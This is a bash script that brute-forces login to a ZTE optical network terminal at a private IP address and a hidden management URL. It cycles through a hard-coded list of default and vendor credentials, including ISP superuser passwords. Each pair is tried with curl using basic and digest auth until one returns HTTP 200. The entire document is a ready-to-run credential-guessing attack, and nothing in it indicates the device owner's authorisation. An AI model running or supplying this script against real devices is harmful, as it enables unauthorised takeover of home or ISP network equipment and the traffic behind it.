#!/bin/bash

DEVICE_IP="192.168.44.189"
URL="http://192.168.44.189:58000/gMaCiLdHbAdS"

echo "=== TESTING ZTE ONT CREDENTIALS ==="
echo ""

# Common ZTE ONT credentials
CREDENTIALS=(
    "admin:admin"
    "acs:acsadmin12345"
    "user:user"
    "root:root"
    "zte:zte"
    "admin:password"
    "admin:Zte521"
    "telecomadmin:nE7jA%5m"
    "support:support"
    "acs:acs"
)

for cred in "${CREDENTIALS[@]}"; do
    echo "Testing credentials: $cred"
    
    # Test with basic auth
    response=$(curl -s -w "%{http_code}" --connect-timeout 3 -u "$cred" "$URL" -o /dev/null)
    echo "  Basic Auth: HTTP $response"
    
    # Test with digest auth
    response=$(curl -s -w "%{http_code}" --digest --connect-timeout 3 -u "$cred" "$URL" -o /dev/null)
    echo "  Digest Auth: HTTP $response"
    
    if [[ $response == "200" ]]; then
        echo "  ✓ SUCCESS with $cred"
        break
    fi
    
    echo ""
done

echo ""
echo "=== TESTING SELESAI ==="
